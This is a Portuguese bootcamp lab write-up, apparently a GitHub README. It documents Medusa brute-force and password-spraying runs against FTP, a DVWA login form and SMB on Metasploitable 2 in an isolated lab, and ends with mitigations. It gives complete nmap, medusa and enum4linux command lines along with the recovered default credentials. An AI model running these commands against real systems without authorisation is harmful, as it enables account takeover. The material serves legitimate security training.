# 🔐 Ataques de Força Bruta com Medusa em Ambiente Controlado (Kali Linux)
 
> Desafio de projeto — DIO
> Simulação de ataques de força bruta (FTP, formulário web DVWA e SMB) usando **Kali Linux** e **Medusa**, contra ambientes intencionalmente vulneráveis (**Metasploitable 2** e **DVWA**), com documentação de testes, evidências e recomendações de mitigação.
 
⚠️ **Aviso legal e ético:** todos os testes descritos aqui foram realizados **exclusivamente em laboratório próprio, isolado em rede interna (host-only)**, contra máquinas virtuais criadas para fins educacionais (Metasploitable 2 e DVWA). Nenhum sistema de terceiros foi atacado. Não utilize essas técnicas contra sistemas sem autorização explícita — isso é crime (Lei 12.737/2012 no Brasil e legislações equivalentes em outros países).
 
---
 
## 📑 Índice
 
- [Objetivo](#-objetivo)
- [Ambiente de Laboratório](#-ambiente-de-laboratório)
- [Topologia de Rede](#-topologia-de-rede)
- [Ferramentas Utilizadas](#-ferramentas-utilizadas)
- [Wordlists](#-wordlists)
- [Cenário 1 — Força Bruta em FTP](#-cenário-1--força-bruta-em-ftp)
- [Cenário 2 — Automação de Login no DVWA](#-cenário-2--automação-de-login-no-dvwa-formulário-web)
- [Cenário 3 — Password Spraying em SMB](#-cenário-3--password-spraying-em-smb)
- [Validação de Acesso](#-validação-de-acesso)
- [Recomendações de Mitigação](#-recomendações-de-mitigação)
- [Estrutura do Repositório](#-estrutura-do-repositório)
- [Aprendizados](#-aprendizados)
- [Referências](#-referências)
 
---
 
## 🎯 Objetivo
 
Compreender, na prática, como funcionam ataques de força bruta e password spraying contra serviços comuns (FTP, aplicações web e SMB), utilizando o **Medusa** no **Kali Linux**, e documentar o processo técnico de ponta a ponta: preparação do ambiente, execução dos ataques, validação dos acessos obtidos e proposição de contramedidas.
 
## 🧪 Ambiente de Laboratório
 
| Máquina | Função | Sistema | Rede |
|---|---|---|---|
| VM1 | Atacante | Kali Linux | Host-only / Interna |
| VM2 | Alvo | Metasploitable 2 (FTP, SMB) | Host-only / Interna |
| VM3 (ou container na VM2) | Alvo | DVWA | Host-only / Interna |
 
- Hypervisor: VirtualBox
- Tipo de rede: **Host-only Adapter** (isola o laboratório da rede local/física)
- IP do Kali (atacante): `_____` *(preencher)*
- IP do Metasploitable 2 (alvo): `_____` *(preencher)*
- IP/porta do DVWA: `_____` *(preencher, ex: 192.168.56.102:80)*
 
> Preencher após configurar as VMs. Use `ip a` no Kali e `ifconfig` no Metasploitable para obter os IPs.
 
## 🗺️ Topologia de Rede
 
```
 [ Kali Linux ]  <---- rede host-only (192.168.56.0/24) ---->  [ Metasploitable 2 ]
   (atacante)                                                    (FTP, SMB, DVWA)
```
 
## 🛠️ Ferramentas Utilizadas
 
- **Kali Linux** — distribuição para testes de segurança
- **Medusa** — ferramenta de força bruta paralela para múltiplos serviços/protocolos
- **Nmap** — reconhecimento e enumeração de serviços/portas abertos
- **enum4linux / smbclient** *(opcional)* — enumeração de usuários SMB
- **Metasploitable 2** — VM intencionalmente vulnerável, alvo do laboratório
- **DVWA (Damn Vulnerable Web Application)** — aplicação web vulnerável para testes de login
 
## 📋 Wordlists
 
Wordlists simples usadas nos testes (disponíveis em `/wordlists`):
 
- `users.txt` — lista de usuários comuns/testados
- `passwords.txt` — lista de senhas comuns/testadas (ex: baseada em `rockyou.txt` reduzida, ou senhas fracas conhecidas do Metasploitable 2: `msfadmin`, `user`, `admin`, `root`, `123456` etc.)
 
> Dica: o Metasploitable 2 tem usuários/senhas conhecidos publicamente (ex: `msfadmin:msfadmin`) — use isso para validar que o ataque está funcionando antes de testar senhas "desconhecidas".
 
---
 
## 🔑 Cenário 1 — Força Bruta em FTP
 
### Reconhecimento
 
```bash
nmap -p 21 -sV 192.168.56.X
```
 
### Ataque com Medusa
 
```bash
medusa -h 192.168.56.X -U wordlists/users.txt -P wordlists/passwords.txt -M ftp
```
 
| Parâmetro | Significado |
|---|---|
| `-h` | host alvo |
| `-U` | arquivo com usuários |
| `-P` | arquivo com senhas |
| `-M` | módulo/protocolo (ftp) |
 
### Resultado
 
- Usuário encontrado: user
- Senha descoberta: msfadmin
 
📸 Evidência:

<img width="788" height="430" alt="image" src="https://github.com/user-attachments/assets/165cef1f-355e-4cd1-b550-e97e3ea3f7d6" />

 
---
 
## 🌐 Cenário 2 — Automação de Login no DVWA (formulário web)
 
### Preparação
 
1. Configurar o nível de segurança do DVWA (`DVWA Security`) — registrar qual nível foi usado (low/medium/high) para contextualizar os resultados.
2. Capturar, via proxy (Burp Suite) ou inspeção do formulário, os parâmetros do POST de login (campo usuário, campo senha, token CSRF se houver, cookie de sessão).
 
### Ataque com Medusa (módulo web-form)
 
```bash
medusa -h 192.168.56.X -U wordlists/users.txt -P wordlists/passwords.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```
 
> Ajustar o módulo `FORM` com os nomes reais dos campos e a string de falha (`F=`) observados no DVWA.
 
### Resultado
 
- Usuário encontrado: admin
- Senha descoberta: password
 
📸 Evidência: 

<img width="891" height="784" alt="image" src="https://github.com/user-attachments/assets/f59a804a-6c03-4f32-974d-ee0e63255917" />

 
> ⚠️ Nota sobre CSRF: se o DVWA estiver em nível de segurança mais alto, o token CSRF muda a cada requisição, o que invalida ataques de força bruta simples — documentar essa limitação é parte do aprendizado.
 
---
 
## 🗃️ Cenário 3 — Password Spraying em SMB
 
### Enumeração de usuários
 
```bash
enum4linux -U 192.168.56.X | tee enum4_output.txt
```
 
### Password Spraying com Medusa
 
```bash
medusa -h 192.168.56.X -U wordlists/smb_users.txt -p wordlists/senhas_spray.txt -M smbnt -t 2 -T 50
```
 
> No password spraying, testa-se **uma senha comum contra muitos usuários** (ao invés de muitas senhas contra um usuário), reduzindo o risco de bloqueio de conta por excesso de tentativas.
 
### Resultado
 
- Usuário encontrado: msfadmin
- Senha descoberta: msfadmin
 
📸 Evidência: 

<img width="1286" height="424" alt="image" src="https://github.com/user-attachments/assets/762f45ff-37fa-4601-a97f-25209172e759" />

---
 
## ✅ Validação de Acesso
 
Para cada credencial obtida, validar o acesso real ao serviço:
 
```bash
ftp 192.168.56.X          # testar login FTP encontrado
smbclient -L //192.168.56.X -U usuario   # testar login SMB
```
 
E, no caso do DVWA, realizar login manual via navegador com a credencial encontrada para confirmar.
 
## 🛡️ Recomendações de Mitigação
 
- **Políticas de senha forte** — exigir senhas longas, complexas e sem reutilização.
- **Bloqueio de conta (account lockout)** após N tentativas falhas.
- **Rate limiting / throttling** nas tentativas de autenticação (FTP, SMB, formulários web).
- **MFA (autenticação multifator)** sempre que possível, especialmente em serviços expostos.
- **Desabilitar usuários/serviços padrão** não utilizados (ex: contas de teste do Metasploitable).
- **Monitoramento e alertas** (SIEM/IDS) para múltiplas tentativas de login falhas em curto intervalo.
- **CAPTCHA** em formulários web de login.
- **Segmentação de rede** — serviços como FTP/SMB não deveriam estar expostos diretamente à internet.
- **Tokens CSRF e proteção de sessão** em aplicações web, dificultando automação de formulários.
 
## 📁 Estrutura do Repositório
 
```
.
├── README.md
├── wordlists/
│   ├── users.txt
│   └── passwords.txt
├── images/
│   ├── ftp-ataque.png
│   ├── dvwa-ataque.png
│   └── smb-spray.png
└── scripts/            (opcional: scripts auxiliares usados no desafio)
```
 
## 📚 Aprendizados
 
- _____ (escreva aqui, em 3–5 bullets, o que você mais aprendeu: dificuldades, surpresas, diferenças entre os três cenários, etc.)
 
## 🔗 Referências
 
- [Medusa – Documentação oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Nmap – Manual Oficial](https://nmap.org/book/)
- [Metasploitable 2 – Documentação](https://docs.rapid7.com/metasploit/metasploitable-2/)
 
---
 
📌 Projeto desenvolvido como parte do desafio de bootcamp da **DIO**.
